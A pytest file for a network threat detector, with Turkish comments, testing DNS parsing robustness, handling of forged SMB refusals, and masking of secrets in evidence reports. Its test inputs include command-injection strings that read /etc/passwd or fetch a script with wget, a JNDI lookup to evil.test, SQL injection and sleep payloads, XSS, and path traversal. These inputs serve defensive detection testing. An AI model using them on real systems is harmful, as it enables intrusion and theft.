# tests/test_audit5_urgent.py
"""Beşinci denetimin yayını engelleyen bulguları: kilitlenme (B-01), düşen kural (B-02), sızan sır (B-03)."""
import struct
import time
from urllib.parse import quote

import pytest
from scapy.all import DNS, DNSRR

import config
from modules.app_layer.evidence_masking import mask_evidence, mask_path
from modules.app_layer.http import read_http
from modules.app_layer.smb import SmbCommand, SmbMessage
from modules.models import ThreatSeverity
from modules.scapy_layers import read_dns_answers
from modules.threat_detector import ThreatDetector
from tests.test_audit3_rules import CLIENT, SERVER, _found, _get, _packet, _post
from tests.test_logins_distributed import _ssh

MEDIUM = ThreatSeverity.MEDIUM
SECRET = "SirDeger7Q"

# --- B-01: başlığın yazdığı sayı kadar dönen okuma ---


def test_answer_count_in_the_header_does_not_drive_the_work():
    record = b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 60, 4) + bytes((1, 2, 3, 4))
    packet = DNS(struct.pack("!HHHHHH", 7, 0x8180, 1, 65535, 0, 0) + b"\1a\0\0\1\0\1" + record)
    started = time.perf_counter()
    assert read_dns_answers(packet) == (("1.2.3.4", "a"),)
    assert time.perf_counter() - started < 0.05


def test_every_answer_is_still_read():
    records = [DNSRR(rrname="a.test", type=kind, rdata=data)
               for kind, data in (("CNAME", "b.test"), ("A", "1.1.1.1"), ("AAAA", "2001:db8::1"), ("A", "2.2.2.2"))]
    packet = DNS(bytes(DNS(qr=1, qd=[_question()], an=records)))
    assert [ip for ip, _name in read_dns_answers(packet)] == ["1.1.1.1", "2001:db8::1", "2.2.2.2"]


def _question():
    from scapy.all import DNSQR
    return DNSQR(qname="a.test")


# --- B-02: istemcinin uydurduğu ret yanıtı ---


def _refusal(offset, src, sport, dst, dport):
    command = SmbCommand(2, "SESSION_SETUP", True, 0xC000006D, True, 1, 0)
    return _packet(offset, src, sport, dst, dport, flags="PA", app=SmbMessage((command,)))


def _failed(packets):
    detector = ThreatDetector()
    findings = detector.detect(packets)
    return {f.rule_id for f in findings}, detector.failed_rules


@pytest.mark.parametrize("sources", [1, 30])
def test_forged_refusals_neither_drop_the_rule_nor_invent_a_finding(sources):
    forged = [
        _refusal(5 + i * 0.1, f"203.0.113.{i % sources + 1}", 50000 + i, SERVER, 445)
        for i in range(config.LOGIN_BURST_CONNECTION_THRESHOLD * 3)
    ]
    assert _failed(forged) == (set(), [])
    rules, failed = _failed(_ssh(10) + forged)
    assert not failed
    assert "SEC-LOGIN-BURST-001" in rules


@pytest.mark.parametrize("port", [139, 445])
def test_refusals_of_the_server_still_count(port):
    packets = [_refusal(i, SERVER, port, CLIENT, 50000 + i) for i in range(config.LOGIN_BURST_CONNECTION_THRESHOLD)]
    assert _found(packets, "SEC-LOGIN-BURST-001") == [MEDIUM]


# --- B-03: rapora giren sırlar ---

COMMANDS = [
    "mysql -u root --password {}", "mysql -u root --password={}", "mysqldump --password '{}' db",
    "aws configure set aws_secret_access_key {}", "aws configure set aws_session_token {}",
    'wget --header="X-Auth-Key:{}" http://1.2.3.4/a', "curl -H 'X-Auth-Key: {}' http://1.2.3.4/a",
    "curl -H X-Anahtar:{} http://1.2.3.4/a", "curl --header 'X-Oturum: Kod a {}' http://1.2.3.4/a",
    "curl -b 'oturum={}' http://1.2.3.4/a", "wget --http-password {} http://1.2.3.4/a",
    "redis-cli config set requirepass {}", "docker login -u a -p {} r.test", "ldapsearch -D cn=a -w {} -b dc=a",
    "net use z: \\\\h\\c /user:a {}", "psexec \\\\h -u a -p {} cmd", "sqlcmd -S h -U a -P {}", "7z x -p{} a.7z",
    "gpg --batch --passphrase {} a.gpg", "tool --api-key {}", "tool --client-secret={}", "set X_API_KEY {}",
    "export AWS_SECRET_ACCESS_KEY={}", "echo parolam {}", "password is {}", "X-Auth-Key: {}", "sid={}",
]


@pytest.mark.parametrize("command", COMMANDS)
def test_secrets_in_commands_do_not_reach_the_evidence(command):
    text = command.format(SECRET)
    for shown in (mask_evidence(text), mask_evidence(quote(text)), mask_evidence(quote(text).replace("%20", "+"))):
        assert SECRET not in shown and "7Q" not in shown, shown
    assert mask_evidence(text).split()[0] == text.split()[0] or " " not in text or ":" in text.split()[0]
    findings = ThreatDetector().detect(_get(f"/p?ip=1;{quote(text, safe='')};cat%20/etc/passwd"))
    assert {f.rule_id for f in findings} >= {"SEC-CMDI-001"}, "Maske saldırıyı kurallardan sakladı"
    assert SECRET not in str(findings)


@pytest.mark.parametrize("token", [
    "AKIAIOSFODNN7EXAMPLE", "ghp_" + "a1B2" * 9, "glpat-" + "x" * 20, "xoxb-1234567890-abc",
    "eyJhbGciOiJI.eyJzdWIiOi.SflKxw", "AIza" + "S" * 35,
])
def test_keys_known_by_their_shape_are_hidden(token):
    assert token not in mask_evidence(f"; cat /etc/passwd # {token}")


@pytest.mark.parametrize("text", [
    "1' UNION SELECT user,password FROM users WHERE id=1", "1 union select secret_key from t", "../../etc/passwd",
    ";cat /etc/passwd", ";wget http://1.2.3.4/a.sh -O /tmp/a", "${jndi:ldap://evil.test/a}",
    "<script>alert(1)</script>", "x --header=\"Content-Type: application/json\" http://h", "ls -la /home",
    "tar -xzf a.tgz", "uname -a",
    "auth=${jndi:ldap://evil.test/a}", "key=../../etc/passwd", "keyboard layout", "monkey 12",
])
def test_the_attack_itself_stays_readable(text):
    assert mask_evidence(text) == text


@pytest.mark.parametrize("path", [
    f"/api/{SECRET}/x", "/r/550e8400-e29b-41d4-a716-446655440000", "/t/9f86d081884c7d659a2feaa0c55ad015",
    "/i/ABCDEFGHIJKLMNOPQRSTUVWXYZABCDEFGH", f"/api/{SECRET}",
])
def test_keys_in_the_path_are_hidden(path):
    assert mask_path(path) == "/".join("***" if len(part) > 5 else part for part in path.split("/"))


@pytest.mark.parametrize("path", [
    "/phpMyAdmin2/index.php", "/wp-content/plugins/a", "/uploads/aB3xYz9Q.php", "/Rapor2024", "/kayit/1234567890",
    "/cgi-bin/.%2e/.%2e/bin/sh", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/2024-12-25/", "/api/v2/users",
])
def test_ordinary_paths_stay_readable(path):
    assert mask_path(path) == path


def test_key_in_the_path_is_hidden_in_every_web_finding():
    findings = ThreatDetector().detect(_get(f"/api/{SECRET}/x?ip=1;cat%20/etc/passwd"))
    assert findings and SECRET not in str(findings)
    findings = ThreatDetector().detect(_get(f"/{'a' * 74}/{SECRET}/x?ip=1;cat%20/etc/passwd"))
    assert "SirDe" not in str(findings), "Kesilen anahtar tanınmadı"


@pytest.mark.parametrize("name", ["oturum", "PHPSESSID", "connect.sid", "a"])
@pytest.mark.parametrize("value", [SECRET, "s%3A" + SECRET + ".aB%2Bc9", SECRET + "=="])
def test_cookie_value_is_hidden_whatever_its_name(name, value):
    message = read_http(f"GET /p HTTP/1.1\r\nHost: w\r\nCookie: {name}={value}' UNION SELECT 1,2-- \r\n\r\n".encode())
    assert SECRET not in str(message)
    assert "' UNION SELECT 1,2" in message.suspect_headers[0][1]
    assert not message.has_credentials


@pytest.mark.parametrize("name", ["a", "sess", "PHPSESSID"])
@pytest.mark.parametrize("value", [
    "abcdefgh'%20union%20select%201,2", "abcdefgh'/**/union/**/select/**/1,2",
    "1'%7C%7Csleep(5)%7C%7C'", "1'||sleep(5)||'", "1%27%20OR%20%271%27=%271",
])
def test_masking_the_cookie_does_not_hide_the_attack(name, value):
    assert _found(_get("/", f"Cookie: {name}={value}".encode()), "SEC-SQLI-001") == [MEDIUM]


@pytest.mark.parametrize("value", ["123456+union+select+1", "abcdef1/**/union/**/select", "x=1%7C%7Csleep(5)"])
def test_attack_words_are_not_taken_for_a_key(value):
    shown = _get("/", f"Cookie: sess={value}".encode())[0].app.suspect_headers[0][1]
    assert ("union" in shown and "select" in shown) or "sleep(5)" in shown


@pytest.mark.parametrize("value", ["1;cat%20/etc/passwd", "a|wget%20http://1.2.3.4/a", "$(whoami)", "a%0Abash%20-i"])
def test_command_behind_a_password_name_is_found_and_hidden(value):
    findings = ThreatDetector().detect(_get(f"/p?ip=1%20--password={value}"))
    assert "SEC-CMDI-001" in {f.rule_id for f in findings}
    assert "passwd" not in str(findings) and "1.2.3.4" not in str(findings)


@pytest.mark.parametrize("password", [
    "a;cat food", "x|y;z", "$(gizli)", "sh;ls", "P;rm9-f", "a`b`c", "whoami;", "b&&cat",
])
def test_strong_password_is_not_a_command(password):
    assert _found(_post(f"user=a&password={quote(password)}"), "SEC-CMDI-001") == []


@pytest.mark.parametrize("header", ["X-Forwarded-For: 192.168.100.200' or 1=1-- -", "X-Surum: 1.2.3.4' or 1=1-- -"])
def test_harmless_header_values_stay_readable(header):
    message = _get("/", header.encode())[0].app
    assert message.suspect_headers[0][1] == header.partition(": ")[2]


def test_unknown_header_with_a_random_value_is_hidden():
    message = _get("/", f"X-Kod: {SECRET}aa11' or 1=1-- -".encode())[0].app
    assert SECRET not in str(message)


def test_wider_masks_do_not_invent_a_cleartext_credential():
    """Kanıt maskesi tespitten sonra çalışır; olağan bir aramayı parola gönderimi saydırmamalı."""
    for packets in (_get("/search?q=aws_secret_access_key%20rotation"), _post("note=mysql --password secenegi"),
                    _get("/", b"Cookie: oturum=" + SECRET.encode())):
        assert ThreatDetector().detect(packets) == []


def test_masking_a_hostile_text_is_fast():
    for text in ("a_" * 8000, "--" * 8000, "key" * 5000, "-H " * 5000, "curl -b " * 2000, "/a1" * 5000,
                 "password " * 2000, "docker " * 2000, "eyJ" * 5000):
        started = time.perf_counter()
        mask_evidence(text), mask_path(text)
        assert time.perf_counter() - started < 1.0, text[:10]


def test_verbose_output_hides_the_secret(capsys):
    from types import SimpleNamespace

    from main import _print_verbose_details
    packets = _get(f"/p?ip=1;mysql%20--password%20{SECRET}")
    _print_verbose_details(SimpleNamespace(threat_intel={}, packets=packets, findings=[]))
    assert SECRET not in capsys.readouterr().out

